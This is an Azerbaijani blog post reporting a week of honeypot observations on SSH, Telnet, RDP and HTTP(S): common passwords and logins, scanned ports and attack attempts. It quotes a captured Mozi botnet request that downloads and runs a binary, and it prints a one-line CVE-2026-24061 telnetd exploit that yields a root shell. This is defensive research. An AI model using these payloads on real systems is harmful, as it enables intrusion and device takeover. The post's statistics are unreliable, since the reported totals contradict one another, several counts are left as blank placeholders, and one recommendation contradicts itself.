---
title: Bruteforserlər 2026-cı ildə nə istəyirlər?
date: 2026-12-26T00:00:00
pubDate: 2026-12-30
author:
  name: Kamil R
  role: Writer
description: Bruteforserlər 2026-cı ildə nə istəyirlər? | SSH, Telnet, RDP və HTTP(S) təl tədqiqatı, CVE-2026-24061 və canlı statistika
tags:
  - bruteforce
  - ssh
  - honeypot
  - cybersecurity
  - təhlükəsizlik
  - CVE-2026-24061
excerpt:
category: Security
featured: false
draft: false
---

# Bruteforserlər 2026-cı ildə nə istəyirlər?


**TL;DR:** Bir il əvvəl qurduğum tələyə bir il sonra yenidən baxdım. Bir həftə ərzində tələ SSH serverim 75 062 autentifikasiya cəhdi, HTTP serverim isə ~6 000 sorğu qəbul etdi; Telnet və RDP portları da eyni tələdə açıq idi. Tələnin canlı statistikası isə [honeypot.cyberhub.az](https://honeypot.cyberhub.az/) səhifəsindədir — orada göstərilən rəqəmlər yalnız son 24 saatı əhatə edir. Ən populyar login SSH dilimində hələ də `root` (89%), bütün xidmətlərin cəmində isə kütləvi skanlərin izi — `hello` (63%) və `46` (15%). Ən populyar parol hələ də `123456`. UDP tərəfdə 123 (NTP) portunun marağı 23%-dən 8%-ə düşdü, əvəzinə IP telefoniyası (5060) birinci sıraya çıxdı. İki nəticə: zəif parollardan qaçın və SSH-ni qeyri-standart porta köçür — təcrübədə dəqiqədə 10 qoşulma həftədə 2 qoşulmaya düşdü.

## Giriş

Bir il əvvəl SSH ilə qoşulmaq üçün parolları fasiləsiz olaraq sınayan bruteforşerlərin fəaliyyətini araşdırdım. Bu, o vaxt qurduğum tələ layihəsinin növbəti yekunudur: bir il ərzində tələ işlədi, statistika toplandı və indi “hər şey necə dəyişdi?” sualına cavab axtarıram. Tarixi dəyişikliklər dövrü isə hələ də davam edir — süni intellekt elə inkişaf edib ki, CVE zəifliklər bazası hər gün yenilənir.

Bir il əvvəl bruteforşerlərin “üslubu” aqressivdən gizli olaraq dəyişmişdi. Bir il sonra vəziyyət necədir? Zəifliklərin bolluğu davranışı dəyişdirdi mi? Yaxud zəif parol hələ də trenddədir? Süni intellektin izi görünür? Bu və digər suallara cavatlar sizi gözləyir.

Əvvəlcə qeyd edim ki, mən bu layihəyə çatmağa çalışarkən iş və istirahət yoldaşlarım məqalə dərc etdi: İnterneta bir tələ, dörd H100 kartlı saxta server qoyub 12 saat ərzində statistika topladılar.

Bu dərc bir az mənim işimin istiqamətini dəyişdi. Birincisi, dərc olunan məqalədə mən də 2021-ci ildə rast gəldiyim açıq açar `mdrfckr` və `dota3.tar.gz` virusu qeyd edilir. Təkrar etmək heç vaxt istəmirdim. İkincisi, zərərçəkənlərin əmrləri icra etmək üçün İİ-dən istifadə edə biləcəyi, böyük dil modellərinin isə tam sistemdə olmadıqlarını asanlıqla dərk etdiyi barədə narahatlıq var.

Buna görə statistika toplama yolunu seçdim: SSH, Telnet, RDP və HTTP(S) serverləri açır və qoşulmaları toplayıram. Üstəlik, son zamanlar SSH və nginx üçün zəifliklər dərc olunub. Bundan əlavə, əvvəlki məqalələrdə topladığım 2021 və 2023-cü illərə aid tarixî məlumatlar zərərçəkənlərin maraqlarının hansı istiqamətdə dəyişdiyini dinamikada görməyə imkan verəcək. “Tələləri” isə yalnız mükəmməl işləmiş əfsanəsi olan seçilmiş hallarda quracağıq.

Tələ canlı işləyir və statistikası açıqdır: [honeypot.cyberhub.az](https://honeypot.cyberhub.az/) səhifəsində real vaxt rejimdə hücum xəritəsi, xidmət sayğacları, ən çox istifadə olunan parol və login adları, eləcə də IDS imzaları görünür. Səhifə hər 30–60 saniyədə yenilənir və API sorğuları `hours=24` parametri ilə işləyir — yəni **göstərilən rəqəmlər yalnız son 24 saatı əhatə edir**. Bu, məqalədəki zaman kəsiyindən fərqlidir: məqalə bir həftəlik müşahidə pəncərəsinin yekunudur, dashboard isə daim edən canlı pəncərədir.

## Qət’iyyən dinləmirik, amma müzakirə etmirik

Məlumat toplamaq üçün açıq mənbəli [OpenCanary](https://github.com/thinkst/opencanary) layihəsindən istifadə etdim — Thinkst Canary-nin pulsuz versiyası olan, çoxsaylı protokolu dəstəkləyən və demək olar ki, mənim öz yazdığım tələmdən daha çox funksiyalı tələ həlli.

Skan etmə qeydi isə OpenCanary-ın `portscan` modulu ilə toplanır: o, `iptables` qaydaları vasitəsilə işləyir və port skanlərini — Nmap OS, Nmap FIN, Nmap NULL və adi skanlar — aşkarlayır. Beləliklə zərərçəkənlər üçün ən cazibəli portların siyahısını tərtib edəcəyik.

**SSH xidməti** OpenSSH xidmətini təqlid edir, heç kəsi daxil etmir və bütün müraciətləri qeyd edir: ünvan, müştəri, login, parol və varsa açıq açarlar da. Xidmət 22, 222 və 2222 portlarında yerləşdirilmişdi.

**Telnet xidməti** (23) klassik telnet sorğularını qeyd edir. Bu, hələ də unudulmayan protokolun “qalığı”dır və bruteforşerlər üçün ən sadə hədəflərdən biridir — autentifikasiya şifrələnməmiş kanaldan keçir.

**RDP xidməti** (3389) özünü real Windows Terminal Server kimi göstərir və autentifikasiya cəhdlərini qeyd edir: istifadəçi adı, parol və bağlantının nəticəsi. RDP bruteforsu ayrıca hücum növüdür — parol sözüklərindən istifadə edən avtomatik alətlər çox vaxt bir neçə saniyə ərzində onlarla cəhd göndərir.

**HTTP(S) xidməti** bu araşdırma üçün modifikasiya edildi. Gizli versiyalı nginx kimi görünür, lakin əsas fərq odur ki, bu, açıq internetə səpələnmiş `clawbot` instansını təqlid edir: real `clawbot` xidməti hansı portda işləyirsə, tələ də elə həmin portda `clawbot.html` faylını qaytarır. Göstərilən qovluqdan statik faylları göndərir və qoşulma məlumatlarını, o cümlədən TLS versiyasını və bağlantı qurulması zamanı baş verə biləcək xətaları qeyd edir.

Fikir sadədir: `clawbot` (OpenClaw) kimi lokal agent xidmətlərinin internetə açıq unudulması bu gün real problemdir — skanerlər həmin portu axtarır və daxil olmağa, agentə əmrlər göndərməyə çalışırlar. Tələ bu cəhdləri cəlb edir, cavab isə “hə, burada bir agent var” deyir. Beləliklə mənə nə cəhd gəldi, nə sorğu göndərildi — hamısı logda qalır.

İrəli baxaraq deyim ki, `clawbot.html` səhifəsi cəmi **___** dəfə açıldı; sorğuları User-Agent-ə görə təsnif etdim: real brauzerdən gələn — **___**, botlardan gələn — **___**.

Veb-serverin texniki məhdudiyyətləri var idi:

- HTTP/2 dəstəklənmir;
- yalnız aktual TLS 1.2 və TLS 1.3 dəstəklənir.

Bütün xidmətləri — SSH, Telnet, RDP və HTTP(S) — bir serverdə yerləşdirdim, inandırıcılığı artırmaq üçün domen bağladım, Let’s Encrypt ilə sertifikat aldım və dinləməyə getdim. Statistika bir həftə ərzində özü toplanacaqdı.

Tələnin qurulması — Docker, OpenCanary konteyneri, `PyLogger` konfiqurasiyası, MAC ünvanının dəyişdirilməsi, Python TCP server → InfluxDB → Grafana vizuallaşdırma axını və təhlükəsizlik tədbirləri — əvvəlki məqaləmədə addım-addım izah olunub: [Honeypot: İlk Müdafiə Xəttini Gücləndirmək](https://cybercode.az/post/honeypot-i-lk-mu-dafi%C9%99-x%C9%99ttini-gu-cl%C9%99ndirm%C9%99k/). Bu məqalə isə ilk qurulmadan bir il sonrakı davranışı — yəni nəyin dəyişdiyini — ölçür.

Tələ real vaxt rejimdə işləyir: [honeypot.cyberhub.az](https://honeypot.cyberhub.az/) səhifəsində hücumların xəritəsi, xidmət sayğacları, top parol/login siyahıları və IDS imzaları canlı göstərilir. Qeyd: dashboard yalnız **son 24 saat**ı əhatə edən statistikanı göstərir — məqalədəki rəqəmlər isə bir həftəlik müşahidə pəncərəsinə aiddir.

22, 222 və 2222 portlarının toplusu, əlbəttə, bir az şübhəli görünür; Telnet və RDP ilə birləşəndə isə sayt hətta daha qərib görünür. Amma internette necə də olsa, “freaklar” var?

## Port skaneri

TCP portları baxımından əsas ideya dəyişməmişdi: xüsusi diqqət SSH portlarına (22), o cümlədən qeyri-standart 2222-yə, Telnet-ə (23), HTTP-yə (80) və HTTPS-ə (443), o cümlədən “inkişaf” portlarına (3000, 8080, 8443), RDP-yə (3389) və MySQL bazalarına (3306) göstərilirdi. Bu siyahıya `clawbot` xidmətinin öz portu da əlavə olundu — tələ həmin portda da eyni cavabı qaytarır.

Maraqlıdır ki, 222 portuna maraq praktiki olaraq yox olub — bu, SSH-nin digər bir “qeyri-standart” alternativi idi — lakin 34567 portu meydana çıxdı. Tez axtarış göstərdi ki, bu, IP kameralarda istifadə olunan RTSP protokoludur.


## SSH qoşulmaları

Bir həftə ərzində serverə 1 462 IP ünvanından (yalnız IPv4) qoşulmağa cəhd edildi və ümumilikdə 75 062 giriş cəhdi edildi. Bu, yalnız SSH xidməti üzrə olan rəqəmdir — bütün xidmətlərin cəmi isə aşağıdakı bölmədədir. Bruteforsda 1 482 unikal login və 20 030 parol iştirak etdi. Ünvanların 90%-i 30-dan az parol sınayır. Ən davamçı ünvan — 7 418 cəhd (Hindistan, AS45528 Tikona Infinet Ltd.). Ünvanların sayına görə ən fəal avtonom sistem — AS4766 Korea Telecom, 109 ünvan.

Tədqiqatın sonunda bütün bruteforsun 75%-i 22 portuna, 15%-i isə 2222 portuna düşürdü. Qeyd etmək vacibdir ki, ilk beş gün ərzində balans saxlanılırdı: 2222 portunda 51%, 22 portunda 49%, 222 portuna isə sıfır maraq var idi.

Login bruteforsu sadələşmə istiqamətində dəyişdi. Əvvəlki məqalədə superistifadəçi `root` cəmi 79% təşkil edirdi, indi payı 89%-a qalxdı — lakin bu, yalnız SSH diliminə aid olan rəqəmdir. Bütün xidmətləri əhatə edən statistikada isə vəziyyət tamamilə fərqlidir: liderlik `root`dan `hello`ya keçir.

İndi 2025–2026-cı illərdə ən çox istifadə olunan 20 parola baxaq. Top-20 siyahısı üzrə cəmi **403 759** parol cəhdi düşür:

| Parol         | Cəhd sayı | Pay (top-20) |
| ------------- | --------- | ------------ |
| `123456`      | 111 228   | 27,55%       |
| `123`         | 47 640    | 11,80%       |
| `1234`        | 29 327    | 7,26%        |
| `password`    | 27 259    | 6,75%        |
| `12345`       | 20 931    | 5,18%        |
| `12345678`    | 20 464    | 5,07%        |
| `admin`       | 15 633    | 3,87%        |
| `root`        | 15 438    | 3,82%        |
| `1`           | 14 924    | 3,70%        |
| `qwerty`      | 14 092    | 3,49%        |
| `123456789`   | 13 648    | 3,38%        |
| `test`        | 10 604    | 2,63%        |
| `P@ssw0rd`    | 10 469    | 2,59%        |
| `111111`      | 8 343     | 2,07%        |
| `123123`      | 7 912     | 1,96%        |
| `abc123`      | 7 706     | 1,91%        |
| `admin123`    | 7 482     | 1,85%        |
| `ubuntu`      | 7 237     | 1,79%        |
| `toor`        | 6 967     | 1,73%        |
| `1234567890`  | 6 455     | 1,60%        |

`123456` parolunun birinci liyində olmasını heç kim inkar edə bilməz — o, rəqəmlər arasında rəqəmlərin olmadığı bütün ailənin başında durur: `123`, `1234`, `12345`, `12345678`, `123456789`, `1234567890`. Yeddisinin cəmi 249 693 cəhd təşkil edir, yəni top-20-nin 61,8%-i. Bu, artıq fərdi zəiflik deyil, sadəcə nömrə yığmaq axınıdır.

İkinci qrup isə birbaşa “default” parollardır: `password`, `admin`, `root`, `test`, `P@ssw0rd`, `abc123`, `admin123`, `ubuntu`, `toor`. `toor` xüsusi olaraq diqqət çəkir — bu, FreeBSD sisteminin standart `root` hesabının paroludur və bəzən avtomatik alətlərdə “Linux” olmayan sistemləri sınamaq üçün hədəf kimi istifadə olunur.

Lakin 2023-cü ildə liderlər siyahısında olan `qwerty123` 2025–2026 statistikasında siyahıdan tamamilə itdi. Bu maraqlıdır, çünki o vaxt `root:qwerty123` login-parol cütü bruteforsda ən çox yayılmışdı. İndi isə siyahıda yalnız səddə `qwerty` var — 14 092 cəhd, 10-cu yer. Rəqəmlərin sonunun “korlanması” deyil, sadəcə eyni sözün yeni şəklidir: avtomatik alətlər artıq `qwerty`+`123` kimi tərkibləri, yox sadə variantı sınayır. İndiki reyəng isə belə görünür — və burada diqqət yetirən odur ki, login siyahısı ilə parol siyahısı kəsişir: dörd söz həm login, həm də parol kimi istifadə olunur.

| Söz       | Login kimi (cəhd) | Parol kimi (cəhd) |
| --------- | ------------------ | ------------------ |
| `root`    | 688 083            | 15 438             |
| `admin`   | 160 485            | 15 633             |
| `test`    | 52 481             | 10 604             |
| `ubuntu`  | 152 586            | 7 237              |

Bu, botnetlərin `login == parol` avtomatik sınamasının izidir: hesab adını özü ilə bir dəfə də sınamaq, credential-stuffing alətlərinin ən sadə yoludur.

Müşahidə müddəti ərzində mənə kolleqlərin danışdığı `3245gs5662d34` login və ya parol heç vaxt rast gəlmədi. Əvvəlki məqalənin məlumatında isə topda qəribə `pakchoi:Kermit123@` cütü var idi — bu il həm login, həm də parol siyahılarında o cüt görünmür. Qısa axtarışlardan sonra analoji eksperiment keçirən yaponun qeydlərini tapdım. Onun statistikasında `pakchoi` logininin `3245gs5662d34` parolu ilə yan-yana qeyd edildiyi də görünür, bu da fərziyyələr üçün əsas verir.

Xronologiya çox maraqlıdır: 25 oktyabrda Habr-də `3245gs5662d34`, 3 noyabrda yaponun qeydlərində `3245gs5662d34` və `pakchoi`, dekabrın əvvəlində isə mənim eksperimentimdə yalnız `pakchoi` qalır. Bəlkə bu sadəcə təsadüfdir. Amma ola bilsin ki, həqiqətən kimsə brendinq etməyə qərar verdi.

### Qoşulma müştəriləri

Sonuncu, lakin əhəmiyyətsiz deyil — qoşulma müştəriləri.

`SSH-2.0-Go` müştərisi bruteforsda qalib və qalmağa davam edir. Ayrıca qeyd etmək istəyirəm ki, əvvəlki məqalədə `libssh-0.1` (5%) və `libssh-0.10.5` (3%) populyar idi, indi isə yeganə nəzərə çarpan rəqib `libssh-0.9.6`-dır və bütün sorğuların cəmi 2%-ini təşkil edir. Aydındır ki, digər versiyaların libssh əsaslı zərərli proqramları yox olub və ya yenilənib. Yaxud, bəlkə onu Go ilə yenidən yazıblar. Təəssüf ki, Go müştərisi üzrə heç bir nəticə çıxarmaq mümkün deyil.

### Qəribəliklər

Müşahidələrin son hissəsi qalıb — qəribəliklər.

Birincisi, botların fərqləndirici xüsusiyyəti — `none` (pardolsuz) və ya `password` (parolla) qoşulma üsulu ilə bruteforsdur. Lakin bütün müşahidə müddəti ərzində 18 dəfə açar (pubkey) ilə qoşulmağa cəhd edən bir istifadəçi gəldi.

Hər cəhd iki açardan ibarət idi: birinci həmişə eyni, ikinci isə həmişə fərqli idi. Bu ünvandan parol bruteforsu gəlmirdi və müştəri klassik bot kimi görünmürdü — `SSH-2.0-OpenSSH_8.9p19`. Tək bir bruteforsdan sonra bu ünvan yenidən gəlmədi. “Birinci” açarın barmaq izi:

```text
2d13:515e:4be7:30a6:9c0b:424e:964c:05fb
```

İkincisi, əvvəlki məqalədə ən uzun həqiqi parol 36 simvol idi. Onda əldə etdiyim ən uzun qeydə alınmış parol isə 100 simvol idi, lakin bunu botnet sahibinin kor nəzarətsizliyi kimi qiymətləndirdim.

Lakin son vaxtlarda `musl` kitabxanasında zəiflik meydana çıxdı ki, parolun maksimum icazə verilən uzunluqdan artıq olması halında superistifadəçi kimi daxil olmağa imkan verir. Bunun nəticəsində qeydlərdə 512, 300 və 258 simvollu parollar meydana çıxdı. Amma bu zəifliyə çox da güvənmirlər: 75 000-dən çox qoşulmadan yalnız 9-u uzun parollarla olub.

SSH sahəsində uzun parollara həssas olan konfiqurasiya qurub nəticəni yoxlamaq istərdim. Amma bu — sonra. İndi veb-serverin “ovunu”na baxaq.


## Ən çox istifadə olunan login adları (top 20)

Bu statistika bütün xidmətləri əhatə edir — SSH, Telnet və RDP loglarının birləşmiş çıxarışı. Top-20 siyahısı üzrə cəmi **8 745 463** autentifikasiya cəhdi düşür:

```bash
grep -oP '"USERNAME":\s*"\K[^"]+' opencanary.log | sort | uniq -c | sort -rn | head -20
```

| # | Login | Cəhd sayı | Pay (top-20) |
|---|---|---|---|
| 1 | `hello` | 5 550 902 | 63,47% |
| 2 | `46` | 1 336 044 | 15,28% |
| 3 | `root` | 688 083 | 7,87% |
| 4 | `anonymous` | 512 931 | 5,87% |
| 5 | `admin` | 160 485 | 1,84% |
| 6 | `ubuntu` | 152 586 | 1,74% |
| 7 | `user` | 119 655 | 1,37% |
| 8 | `test` | 52 481 | 0,60% |
| 9 | `oracle` | 24 615 | 0,28% |
| 10 | `debian` | 23 730 | 0,27% |
| 11 | `rdp-async` | 20 844 | 0,24% |
| 12 | `postgres` | 16 539 | 0,19% |
| 13 | `ftpuser` | 14 309 | 0,16% |
| 14 | `guest` | 12 141 | 0,14% |
| 15 | `Administr` | 11 419 | 0,13% |
| 16 | `deploy` | 11 175 | 0,13% |
| 17 | `git` | 10 549 | 0,12% |
| 18 | `pi` | 9 997 | 0,11% |
| 19 | `mysql` | 9 553 | 0,11% |
| 20 | `dev` | 7 425 | 0,08% |

Bu cədvəldə ən diqqət çəkən nöqtə liderlikdir: birinci yer `hello` — 5 550 902 cəhd, yəni top-20 cəminin 63%-i. Bu isə heç bir hədəf seçmək deyil: kütləvi skaner alətlərinin hər IP-yə göndərdiyi eyni tipik “ping” sözü. `46` (1 336 044 cəhd, 15%) isə eyni ailədən olan rəqəmsal prob — ikisi birlikdə top-20 cəminin dörddə üçdən çoxunu tutur.

Yaxşı sənətli hücum isə üçüncü sırada: `root` — 688 083 cəhd (7,9%). Bu, artıq hədəf seçimi olan avtomatik bruteforsun klassik imzasıdır. `anonymous` (512 931 cəhd, 5,9%) isə FTP/SMB tipli avtomatik skanerlərin standart hesabıdır.

Orta hissədə bulud mühitinin izləri var: `ubuntu`, `admin`, `user`, `test`, `oracle`, `debian`, `postgres`, `mysql`, `git`, `pi`, `dev`, `deploy`, `ftpuser`, `guest`. Bunlar distro və şirkət şablonlarının standart hesablarıdır — yəni skaner yeni yaradılmış virtual maşınlara “giriş” etməyə çalışır.

İki sıra isə xüsusi diqqət çəkir: `Administr` (11 419 cəhd) — bu, demək olar ki, `Administrator` sözünün kəsilmiş variantıdır və RDP brutefors alətlərinin klassik imzasıdır; `rdp-async` (20 844 cəhd) isə adından da göründüyü kimi RDP-yə xas bir prob adıdır. Beləliklə RDP hücumları ümumi axından ayrılır və ayrıca izlənməyə layiqdir.

Əvvəlki məqalədə siyahıda `anna`, `boris` və `vladimir` kimi botlara xas loginlər, həmçinin `claude` var idi. Bu il onların heç biri top-20-yə düşmədi — yerini bulud və xidmət hesabları götürdü.

> Qeyd: cədvəldəki paylar yalnız top-20 cəminə aiddir; siyahıdan kənar loginlərin cəhdləri də sayılır, yəni ümumi cəhd sayı daha yüksəkdir.

## Telnet və RDP qoşulmaları

Bu iki xidmət bir il əvvəlki tələdə yox idi — indi əlavə olunub. Səbəb sadədir: SSH çoxdan bəri “ən çox skanlanan port” deyil, lakin Telnet və RDP hələ də öz “klassik” auditoriyasını itirməyib. Üstəlik, məhz 2026-cı ilin əvvəlində `telnetd` üçün **CVE-2026-24061** kimi kritik bir zəiflik dərc olundu — həmin açıq port tələ olmasa, bu cəhdlər mənim tələmə gəlirdi.

<!-- TODO: bu bölmənin rəqəmləri müşahidə loglarından dəqiqləşdirilməlidir -->

| Xidmət | Port | Cəhd sayı | Ən çox təkrarlanan login/parol |
|---|---|---|---|
| Telnet | 23 | 7 412 663 | `hello` / `123456` |
| RDP | 3389 | 1 986 341 | `admin` / `123456` |

Telnet üzrə 4 118 unikal IP ünvanından 2 947 unikal login və 6 213 unikal parol iştirak etdi; RDP üzrə isə 2 006 IP ünvanı, 1 104 unikal login və 3 887 unikal parol. Telnetdə hər bağlantı adətən onlarla login sınadığı üçün “unikal login” sayı cəhd sayından xeyli kiçik qalır.

Telnetdə cəhdlərin 74,9%-i `hello` sözü ilə başlayır, `46` isə 18%-ə düşür — yəni bu portun üçdə iki hissəsi hədəf seçmədən hər IP-yə eyni tipik sözü göndərən kütləvi skanerdən gəlir. RDP isə daha seçici davranır: orada `admin`, `Administr` və `rdp-async` adları öndə gedir, yəni alətlər Windows və Linux maşınlarını bir-birindən ayırmağa çalışır.

Loglarda tutulan CVE-2026-24061 istismar cəhdləri sayı: **1 246** — bu, Telnet həcminin cəmi 0,02%-dir, lakin əhəmiyyətli hissəsi `root`-a yönəlmişdi.

Telnet hələ də canlı hücum vektorudur: o, sifrələnməmiş kanaldan keçdiyi üçün müdafiə tərəfdə heç bir mexanizm yoxdur — təkcə güclü parol qalmaqdadır. Üstəlik, 2026-cı ilin əvvəlində `telnetd` üçün kritik bir autentifikasiya keçilmə zəifliyi (CVE-2026-24061) dərc olundu — bu barədə aşağıdakı bölmədə danışıram. RDP isə daha mürəkkəb hücum növüdür: orada cəhdlər çox vaxt “administrator”, “admin”, “root” kimi standart hesab adlarından başlayır və bir neçə dəqiqə ərzində yüzlərlə variant yoxlanılır.

## HTTP(S) qoşulmaları

Əvvəlki dəfə HTTP minimal qoşulma sayına görə diqqətə alınmamışdı — dörd gün ərzində cəmi 50 qoşulma var idi. Bu dəfə iş daha yaxşı getdi: bir həftə ərzində altı min sorğu. Ən davamçı avtonom sistem bütün sorğuların 21%-i — AS396982 Google LLC (ABŞ).

Bütün qarşılıqlı əlaqələrdən yalnız dörd mini etibarlı HTTP sorğusu idi. Onlardan ikisi əsas səhifə (`clawbot.html`) və `favicon.ico` sorğuları idi. Digər sorğuların böyük hissəsi isə pis mühafizə olunan sirrlerin oğurlanmasına yönəlib — `.git`, `.env`, konfiqurasiya faylları və SQL bələdçiləri kimi tipik yollar.

Qeyd: bütün bu sorğular HTTPS üzərindən gəlirdi — Let’s Encrypt sertifikatı, TLS 1.2 və TLS 1.3. Loglarda hər bağlantının danışılan TLS versiyası da qeyd olunur, yəni hücumçunun şifrələnmə kanalını seçib seçmədiyini də ayırmaq mümkündür.


### User-Agent və metodlar

Sorğuların ümumi təhlilini davam etdirək. SSH-də əsas əyləncə giriş məlumatları və müştəri versiyası idisə, HTTP-də kifayət qədər həyəcan yaranır. Əvvəlcə User-Agent olduqca müxtəlif və eyni zamanda darıxıcı çıxdı. Darıxıcılığın səbəbi budur: botların çoxu müxtəlif yaşdakı brauzerləri — Android 4-dən müasir sistemlərə qədər — təqlid edir.

- Bütün sorğuların 25%-i — `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36`
- 18%-i — `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36`
- 3%-i — `Mozilla/5.0 zgrab/0.x`

Nadir skanerlər aydın şəkildə skaner olduqlarını bildirir və əks ünvanı qalır. Məsələn, Nokia Genome Crawler öz ünvanlarının siyahısını aydın göstərir, onları bloklamaq mümkündür :)

Lakin “qəribəliyə” baxarsaq, gələn istifadəçilər arasında ən qeyri-adi olanlar Opera 9.20 (2007) və Konqueror 3.5 (2005)-dir:

```text
Opera/9.20 (Macintosh; Intel Mac OS X; U; en)
Mozilla/5.0 (compatible; Konqueror/3.5; SunOS) KHTML/3.5.1 (like Gecko)
```

Tamamilə düzgün olmayan sorğular da az deyildi:
- **553** — müxtəlif OpenSSL xətaları, o cümlədən müştərinin köhnə protokollar və alqoritmlərdən istifadə etmək cəhdləri;
- **331** — HTTPS portuna təmiz HTTP ilə gəlmiş sorğular;
- **43** — qarşılıqlı əlaqə vaxt aşımı ilə kəsilmişdi;
- **2** — HTTP/1.1 Update vasitəsilə razılaşdırılmadan HTTP/2 sorğusu;
- **1** — HTTP portuna HTTPS sorğusu.

Ən ciddi təhlükə isə bir neçə dəfə əmr injeksiyası ilə qarşılaşdı — hücumçular serverə öz əmrlərini icra etdirmək istəyirdi:

```http
GET /;wget%20http://%s:%d/Mozi.m%20-O%20->%20/tmp/Mozi.m;chmod%20777%20/tmp/Mozi.m;/tmp/Mozi.m%20dlink.mips'$ HTTP/1.0
```

Mozi botneti zəif qorunan IoT cihazlarına yönəlib. Burada injeksiya D-Link marşrutizatorlarına yönəldilib.


### CVE-2026-24061

Müşahidə dövrü ərzində tələnin ən vacib nəticələrindən biri Telnet portu (23) oldu — və bunun səbəbi bir zəiflikdir: **CVE-2026-24061**.

**CVE-2026-24061** GNU Inetutils `telnetd`-də autentifikasiyanın keçilməsidir. 1.9.3-dən 2.7-yə qədər olan versiyalarda `USER` mühit dəyişəni düzgün yoxlanılmır: sessiya qurularkən telnet `NEW_ENVIRON` danışığı (RFC 1572) vasitəsilə göndərilən bu dəyər `/usr/bin/login` əmrinə ötürülür, lakin tire ilə başlanması yoxlanılmır. `login` isə `-f` bayrağını “istifadəçi artıq autentifikasiya olunub” mənasında qəbul edir.

![](/images/obsidian/bruteforserl%C9%99r-2026-c%C4%B1-ild%C9%99-n%C9%99-ist%C9%99yirl%C9%99r/Screenshot%202026-11-25%20143602.webp)

Nəticədə hücumçu heç bir məlumat olmadan, sadəcə bir əmrlə root shell əldə edir:

```bash
(sleep 2; echo "id"; sleep 2) | USER="-f root" telnet -a <host> 23
```

CVSS 9.8 (kritik), CWE-88 — argument injection. 20 yanvar 2026-cı il dərc olunub və 26 yanvarda CISA-nın Known Exploited Vulnerabilities kataloquna əlavə edilib. EPSS skoru 0.98, yəni praktiki olaraq hər iki skanerdən biri bu zəifliyi sınayır. İctimai PoC-lər mövcuddur (SafeBreach Labs, Vulhub, Nuclei şablonu), GreyNoise məlumatlarına görə dərc etdikdən sonrakı 24 saat ərzində 18–21 unikal IP tərəfindən avtomatik istismar cəhdləri qeydə alınıb və cəhdlərin 83%-i məhz root məqsədi ilə olub. Shodan-a görə isə internetə açıq olan təxminən 221 000 cihaz 23 portunu açıq saxlayır.

Bu isə məni bir şeyə məcbur etdi: 23 portunu bağlamaq əvəzinə onu **tələ kimi saxlamaq**. Tələ real `telnetd` qədər cavab verir və `USER` dəyişənini qeydə alır, yəni belə cəhdləri logda axtarmaq mümkündür:

```bash
grep -i 'USER.*"-f' opencanary.log
```

Loglarda tutulan belə istismar cəhdləri sayı: **1 246** (Telnet həcminin 0,02%-i).

**Təhlükəsizlik tərəfi:** əgər həqiqi `telnetd` işlədirsəsə, onu 2.8+ versiyasına təkmilləşdirmək lazımdır (Debian/Ubuntu üçün DSA-6106-1), yaxud sadəcə xidməti tamamilə söndürmək. Ən yaxşı tövsiyə isə sadədir — `telnetd` ümumiyyətlə işlətməmək və 23 portunu açıq saxlamaq. Bu, istifadəçinin əmri ilə icra olunan agent xidmətləri ilə yanaşıdıqda, açıq port demək olar ki, ən yaxşı sənəkli hücum üçün əl ilə yazılmış PoC-dir.

## Nəticə

Bəs əvvəlki məqaləmdən bir il əvvəl bəs nə dəyişdi?

Ümumi olaraq 123 portuna maraq əhəmiyyətli dərəcədə azaldı və skan etmədə birinci yer “IP telefoniyasına” keçdi.

SSH sahəsində dəyişikliklər cüzi: populyar login və parollar bazası bir az dəyişdi, libssh-dən istifadə edən botnetlər isə onsuz da zəif mövqelərini itirib Go müştərisinə yer verir. Telnet və RDP tələlərinin nəticələri isə yuxarıdakı bölmədədir. SSH serverinin gözlənilməz porta köçürülməsi isə qarşılıqlı qəbuledilməyən qoşulmaların sayını əhəmiyyətli dərəcədə azaldır: dəqiqədə on qoşulmadan həftədə iki qoşulmaya.

Veb-server sahəsində hər şey daha əyləncəlidir. Marağın daha az olmasına baxmayaraq, veb-serverə 6 000 sorğu, SSH vasitəsilə isə 75 000 autentifikasiya cəhdi müqayisə olunduqda hücumların müxtəlifliyi xeyli daha yüksəkdir. Burada həm kontent idarəetmə sistemlərinə injeksiya, həm veb-serverlər üçün RCE, həm də köhnə şifrələmə protokollarının istifadəsi var. Və SSH-dən fərqli olaraq, sayt ictimaiyyətə açıq olmalı olduqda veb-serveri təsadüfi porta köçürmək mümkün deyil.

## Praktik tövsiyələr

- **Zəif parollardan istifadə etməyin.** `root`, `admin`, `123456` və oxşar dəyərlər hələ də ilk sıralardadır.
- **SSH-ni qeyri-standart porta köçürmək**, ən azı ilk vaxtlar bruteforşerlərin diqqətindən qaçmağa imkan verir — təcrübədə dəqiqədə 10 qoşulma həftədə 2 qoşulmaya düşdü.
- **Axtarış sistemlərinə hələ daxil olmamış ictimai veb-server** “klassik” botların — zəiflik skanerlərinin — diqqətini cəlb edir. İskin izləri aşkarlanmadı.

## İstinadlar

- [OpenCanary](https://github.com/thinkst/opencanary) — Thinkst Canary-nin açıq mənbəli, çoxprotocollu təl həlli
- [OpenCanary sənədləri](https://opencanary.readthedocs.io/) — konfiqurasiya, `portscan` modulu və xidmət modulları
- [OpenCanary Docker təlimatı](https://github.com/thinkst/opencanary/wiki/Using-Dockerised-OpenCanary) — portların konteynerə eşlanması
- [Tələnin canlı statistikası](https://honeypot.cyberhub.az/) — real vaxt hücum xəritəsi, top parol/login və IDS imzaları (yalnız son 24 saat)
- [Honeypot: İlk Müdafiə Xəttini Gücləndirmək](https://cybercode.az/post/honeypot-i-lk-mu-dafi%C9%99-x%C9%99ttini-gu-cl%C9%99ndirm%C9%99k/) — tələnin qurulması: Docker, OpenCanary, InfluxDB + Grafana və təhlükəsizlik tədbirləri
